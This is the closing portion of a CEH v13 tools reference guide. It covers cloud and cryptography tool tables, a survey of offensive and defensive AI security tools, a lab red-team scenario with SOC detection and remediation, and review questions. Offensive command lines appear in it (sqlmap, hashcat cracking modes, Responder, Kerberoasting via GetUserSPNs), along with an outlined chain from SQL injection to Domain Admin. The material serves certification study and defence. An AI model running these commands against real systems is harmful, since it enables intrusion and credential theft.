| **Pacu** | Modular AWS post-exploitation framework abusing IAM permissions (`iam:PassRole`, `sts:AssumeRole`, Lambda/EC2 metadata) to escalate privileges. | **Use Case:** Validating real-world blast radius of over-privileged AWS IAM keys in an authorized sandbox account. |
| **ROADtools (`roadrecon`) / AzureHound** | Enumerates **Microsoft Entra ID (Azure AD)** users, groups, Service Principals, and **Microsoft Graph** permissions offline (`roadrecon`) or into BloodHound. | **Use Case:** Identifying illicit OAuth app consent grants, privileged Entra roles, and hybrid AD-to-Cloud attack paths. |
| **Trivy** | Fast vulnerability and misconfiguration scanner for **Docker/OCI images**, OS packages, Terraform/IaC files, and Kubernetes manifests. | **Use Case:** Blocking vulnerable base images and hardcoded secrets in CI/CD before deploying containers. |
| **Kube-bench / Kube-hunter** | `Kube-bench` checks cluster nodes against **CIS Kubernetes Benchmarks**; `Kube-hunter` actively probes exposed Kubelet (`10250`) and API server (`6443`) flaws. | **Use Case:** Auditing Kubernetes control-plane hardening and pod-to-cluster privilege escalation paths. |
| **Falco** | Cloud-native runtime security engine using **eBPF / kernel syscall hooks** to alert on container escapes, shell spawns inside pods, or sensitive file reads (`/etc/shadow`). | **Use Case:** Real-time Blue Team detection of container runtime breakouts (`--privileged` or `/var/run/docker.sock` abuse). |
| **Elastic Endgame / Elastic Defend** | **EDR** hooking user-space `ntdll.dll` / kernel telemetry to detect **Process Hollowing**, unbacked executable memory, and credential dumping. | **Use Case:** Detecting stealthy in-memory implants and post-exploitation loaders on cloud VMs and endpoints. |
| **Securiti (`securiti.ai`)** | AI-powered **Shadow Cloud Asset & Data Discovery** platform automatically discovering unsanctioned SaaS/cloud data stores, PII, and privacy risks. | **Use Case:** Eliminating "shadow data" blind spots across multi-cloud environments and automating data classification/compliance. |
| **Next-Gen SWGs (`Netskope`, `Cloudflare Gateway`, `Skyhigh`)** | Cloud **Secure Web Gateways** combining TLS inspection, **ML-oriented behavioral anomaly detection**, ATP sandboxing, and DLP. | **Use Case:** Governing employee SaaS/GenAI usage and preventing sensitive source code or PII exfiltration into public LLM prompts. |

---

## 21. Module 20: Cryptography

Cryptography tools test **TLS/PKI deployments**, **encrypt/sign data**, **identify hashes**, and **explore cryptanalytic weaknesses**.

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **OpenSSL** | Implements TLS/SSL, X.509 certificate inspection, CSR generation, RSA/ECC keypairs, AES encryption, and SHA hashing. | **Use Case:** Inspecting live remote TLS certificates, testing weak ciphers, and verifying cryptographic digests.<br>**Example:** `openssl s_client -connect target.com:443 -showcerts` |
| **GnuPG (`gpg`)** | Implements **OpenPGP** hybrid encryption (asymmetric RSA/ECC session-key wrapping + symmetric AES payload) and detached cryptographic signatures. | **Use Case:** Securing sensitive pentest reports/credentials and verifying software package integrity (**Non-Repudiation**). |
| **VeraCrypt / BitLocker** | Full-disk and encrypted container volume engines using **AES-XTS** (plus plausible-deniability hidden volumes in VeraCrypt). | **Use Case:** Enforcing **Data-at-Rest** confidentiality on laptops and pentest engagement drives. |
| **CrypTool (1 / 2 / Online)** | Educational cryptanalysis platform demonstrating classical ciphers (Caesar, Vigenère), RSA factorization, AES modes (**ECB penguin** flaw), and side-channel concepts. | **Use Case:** Visualizing why **ECB mode leaks plaintext patterns** and how padding/key-reuse breaks ciphers. |
| **`hashid` / CyberChef** | `hashid` matches hash lengths and prefixes (`$2b$`, `$6$`) to algorithms; **CyberChef** chains encoding, XOR, Base64, AES, and regex transformations in-browser. | **Use Case:** Identifying unknown captured hashes before feeding them to Hashcat, and decoding obfuscated malware/phishing payloads. |

---

## 22. Cross-Module CEHv13 AI-Powered Tools Matrix and Threat Model

CEH v13 introduces AI across **both sides of the battlefield**. Rather than memorizing 40+ AI tool names in isolation, classify every AI tool into one of **three architectural roles**:

```
+======================================================================================+
|                     CEHv13 AI SECURITY ECOSYSTEM ARCHITECTURE                        |
+======================================================================================+
|                                                                                      |
|  [1] AUTHORIZED PENTEST & OSINT COPILOTS (Productivity Multipliers)                  |
|      |-- Terminal/Workflow : ShellGPT (sgpt), PentestGPT, AutoGPT, HackerGPT         |
|      |-- OSINT/Search      : Taranis AI, OSS Insight, DorkGPT, Cylect.io, DarkGPT    |
|      '-- AppSec/VA         : BurpGPT, Equixly, SmartScanner, Corgea, Beagle Security |
|                                                                                      |
|  [2] ADVERSARIAL / THREAT-ACTOR AI (Force Multipliers & Evasion)                     |
|      |-- Uncensored LLMs   : WormGPT, FraudGPT (BEC, exploit/carding code gen)       |
|      |-- Polymorphic Code  : BlackMamba, ChatGPT-API Python C2 loaders (AMSI bypass) |
|      '-- Impersonation     : DeepFaceLab, Synthesia (Video) | ElevenLabs (Voice)     |
|                                                                                      |
|  [3] DEFENSIVE BLUE-TEAM & SOC AI (Signatureless & Behavioral Defense)               |
|      |-- Malware/EDR       : Malware.AI (Deep Learning), Cynet NGAV, CrowdStrike XDR |
|      '-- Cloud/DLP/SIEM    : Securiti (Shadow Data), Next-Gen SWG ML, SIEM UEBA      |
|                                                                                      |
+======================================================================================+
```

### Quick-Reference AI Tool Comparison by CEH Module

| Module | Representative AI Tools | Core Mechanism / What AI Automates |
| :---: | :--- | :--- |
| **Mod 01** | `ShellGPT`, `PentestGPT`, `HackerGPT`, `BurpGPT`, `AutoGPT`, `CybGPT`, `WormGPT`, `FraudGPT`, `PoisonGPT` | Natural-language-to-command/code generation, stateful pentest planning, HTTP proxy triage, and adversarial/poisoning threat awareness. |
| **Mod 02** | `Taranis AI`, `OSS Insight`, `DorkGPT`, `DorkGenius`, `ChatPDF`, `DarkGPT`, `Cylect.io`, `AnyPicker`, `Explore AI` | NLP news/feed enrichment, NL-to-SQL GitHub analytics, automated Google Dork synthesis, PDF entity Q&A, and no-code scraping. |
| **Mod 04** | `ShellGPT (sgpt)` | Generating Nmap NSE SMB enumeration commands and multi-stage Bash/Python subnet enumeration scripts. |
| **Mod 05** | `Equixly`, `SmartScanner`, `CodeDefender`, `Corgea`, `Fluxguard`, `DryRun Security`, `Pentest Copilot`, `Beagle Security` | ML behavioral web/API baselining, shadow API discovery, automated SAST patch generation, and guided VA execution. |
| **Mod 07** | **Off:** `BlackMamba`, `FakeGPT`, `DeepLocker` / **Def:** `Malware.AI`, `Cynet NGAV`, `CrowdStrike Falcon XDR` | Runtime LLM payload synthesis & DNN-locked triggers vs. binary-to-image Deep Learning classification and unsupervised memory ML. |
| **Mod 09** | `DeepFaceLab`, `Synthesia`, `Vidnoz`, `ElevenLabs`, `VEED.IO`, `Resemble.AI`, `Murf.AI` | CNN/GAN face-swapping video deepfakes and neural RNN voice cloning for executive impersonation & vishing. |
| **Mod 12** | `Dynamic LLM-API C2 Loaders` vs. `SIEM UEBA / ML-NGFW` | Runtime-generated Python modules evading static AMSI/AV vs. behavioral anomaly detection and TLS egress inspection. |
| **Mod 19** | `Securiti`, `Next-Gen SWGs (Netskope, Cloudflare, Skyhigh)` | Automated shadow cloud data/PII discovery and ML-based anomalous SaaS/GenAI data-exfiltration prevention. |

---

## 23. Big Picture: How All CEH Tools Connect Together

No real engagement uses tools in isolation. Every tool is a **data pipe**: the *output* of one module's tool becomes the *target input* of the next module's tool, while Blue Team telemetry observes the exact same artifacts from the opposite side of the wire.

```
[PASSIVE OSINT]        [DISCOVERY & SCAN]      [ENUMERATION]         [EXPLOIT & ACCESS]
theHarvester / crt.sh  Masscan / Nmap -sS -sV  nxc / ldapsearch      SQLMap / Burp / Hydra
  -> subdomains.txt      -> open_ports.xml       -> users & shares     -> shell / creds
         |                      |                       |                     |
         v                      v                       v                     v
[SOC / BLUE TEAM TELEMETRY MIRROR]
Zeek conn.log / DNS    Snort/Suricata Rules    AD Event 4624/4662    WAF + YARA + Elastic EDR
+ GreyNoise triage     + Palo Alto NGFW        + Defender for IoT    + Splunk Correlation SPL
```

### Key Takeaways for Mastering Tools Without Memorization
1. **Group by Protocol, Not Vendor:** `enum4linux`, `smbclient`, `Responder`, and `Impacket` all speak **SMB/RPC/NetBIOS/LLMNR**. Once you understand the protocol, switching tools is effortless.
2. **Passive Before Active:** Always exhaust **Module 02** passive tools (`crt.sh`, `Shodan`, `Censys`, `theHarvester`) before firing noisy **Module 03/05** scanners (`Nmap`, `Nikto`, `Nuclei`).
3. **Every Offensive Action Leaves a Signature:** `Nmap -sX` triggers Snort TCP-flag alerts; `Responder` triggers anomalous LLMNR/NBT-NS replies; `Mimikatz` triggers LSASS access alerts in Sysmon/EDR; `SQLMap` triggers high-rate WAF error spikes unless throttled/tampered.

---

## 24. Real-Time Technical Scenario: Multi-Module Red Team Chain vs. SOC Triage

> **Context:** Authorized internal/external hybrid penetration test against *AcmeFin Corp* lab environment (`10.20.0.0/16`, `acmefin.lab`), tracked alongside the SOC Blue Team investigation.

### Phase 1 — External Footprint to Exposed Web Portal (Mod 02 -> Mod 03 -> Mod 13/15)
- **Fact:** Passive CT log lookup via **`crt.sh`** and **`theHarvester`** reveals `legacy-portal.acmefin.lab` resolving to `203.0.113.45`.
- **Observation:** A targeted **`nmap -sS -sV -p 80,443 203.0.113.45`** scan confirms HTTPS on TCP/443 running an outdated PHP application; **`gobuster dir`** uncovers `/api/invoice.php`.
- **Hypothesis:** Passing raw query parameters to `/api/invoice.php?id=101` without prepared statements may allow **SQL Injection** or **IDOR**.
- **Test:** Captured request in **Burp Suite** is saved to `req.txt` and passed to **`sqlmap -r req.txt --batch --technique=BEU`**.
- **Result:** SQLMap confirms Time/Error-based SQLi and extracts a database service config containing an internal VPN PSK / staging API token.
- **Conclusion:** External web-tier SQLi provides an authenticated foothold toward internal infrastructure.

### Phase 2 — Internal Wireless & Active Directory Pivot (Mod 16 -> Mod 04/06)
- **Fact:** In the onsite lab segment, **`hcxdumptool`** captures a PMKID from a poorly segmented guest-corp bridge AP; **`hashcat -m 22000`** cracks the weak passphrase.
- **Observation:** On the internal LAN, **`nxc smb 10.20.10.0/24`** identifies hosts with SMB signing disabled, while **`Responder`** captures a NetNTLMv2 hash when a workstation mistypes a file share. **`Impacket GetUserSPNs.py`** harvests a Kerberoastable service ticket (`TGS`) for `svc_sql`.
- **Hypothesis:** `svc_sql` has a weak password and local admin privileges mapped by **BloodHound**.
- **Test:** Offline cracking via **`hashcat -m 13100`** recovers `svc_sql`'s password; **`BloodHound`** confirms `svc_sql` -> `AdminTo` -> `APP-SRV01` -> `HasSession` (Domain Admin).
- **Result:** Controlled lateral validation reaches Domain Admin in the lab scope.

### Phase 3 — Blue Team SOC Detection & Containment (Mod 07, 08, 12, 19)
- **Observation:** **Suricata** and **WAF logs** in **Splunk** flag repetitive SQL syntax (`UNION SELECT`, `SLEEP()`) targeting `/api/invoice.php` from `198.51.100.9`. Simultaneously, **Cisco wIPS** logs anomalous PMKID probes, **Zeek** logs `LLMNR` spoofing surges, and **Elastic Defend EDR** flags LSASS handle access (`Event ID 10`) on `APP-SRV01`.
- **Conclusion (Remediation):** Enforce parameterized SQL queries, enable **802.1X** + strong Wi-Fi passphrases, disable **LLMNR/NBT-NS** via GPO, enforce **SMB Signing**, migrate `svc_sql` to a **gMSA** (256-bit auto-rotated password), and deploy **Falco/EDR** runtime alerts.

---

## 25. My Understanding Check

Test your ability to choose the **right tool for the right layer and scenario** (formulate your reasoning before checking any external notes):

1. **Recon Stealth Constraint:** Your rules of engagement forbid sending *any* packets to `targetcorp.com` during Week 1, yet you must discover forgotten subdomains, exposed TLS certificates, and whether developers leaked AWS keys on GitHub. Which **three tools** from Module 02 solve this with zero target packets?
2. **Proxychains Failure Diagnosis:** You pivot through an SSH SOCKS5 proxy using `proxychains4 nmap -sS -p 80,445 10.10.20.15`, and the scan fails or returns unreliable results. Why did `-sS` fail over `proxychains4`, and which Nmap scan flag fixes it?
3. **Clientless Wi-Fi Capture:** During a Module 16 wireless lab, no client devices are currently connected to the target WPA2-PSK access point, so `aireplay-ng` deauthentication has nobody to disconnect. Which tool and attack frame let you still obtain a crackable WPA2 hash?
4. **Mobile SSL Pinning Bypass:** While testing an Android app with **Burp Suite**, the app drops connections with TLS errors even after installing Burp's CA certificate on the device. Which Module 17 tool pair allows you to hook the app at runtime to disable certificate pinning, and which static tool lets you inspect the source code first?
5. **ICS/OT Passive Safety Rule:** Why would a SOC engineer deploy **Microsoft Defender for IoT** (passive SPAN monitoring) instead of running an aggressive **Nessus** or **Nmap `-sV --version-intensity 9`** scan against a live Purdue Level 1 PLC running **Modbus TCP (Port 502)**?
6. **AiTM MFA Bypass Mechanics:** How does **Evilginx2** defeat SMS/TOTP MFA whereas a standard cloned phishing page in **Gophish** or **SET** only captures the username and password?
7. **Post-Exploitation Graph vs. Ticket Forging:** Contrast the exact role of **BloodHound** versus **Rubeus** and **Mimikatz** in a Module 06 Active Directory assessment.
8. **IoT Hardware & Firmware Pipeline:** You acquire a physical smart-camera PCB and a vendor `.bin` update file. Trace the exact tool pipeline from unpacking the `.bin` filesystem (Module 18) -> gaining an interactive console on the PCB -> auditing web CGI flaws (Module 13/14).
9. **AI Polymorphic Malware vs. Static Signatures:** Why do traditional static AV signatures and basic **AMSI** string checks struggle against **BlackMamba** or a **Dynamic LLM-API Python Loader** (Modules 07 & 12), and what category of defensive AI tools catches them?
10. **AI OSINT Tool Selection:** You need to check a target organization's open-source GitHub contributor/technology trends using natural language queries *and* extract hidden staff details from 40 public corporate PDFs without manually reading every page. Which **two Module 02 AI tools** fit these exact tasks?

---

*End of CEH v13 Complete Tools Reference Guide. Return to [🏠 CEH Master Hub](./README.md).*
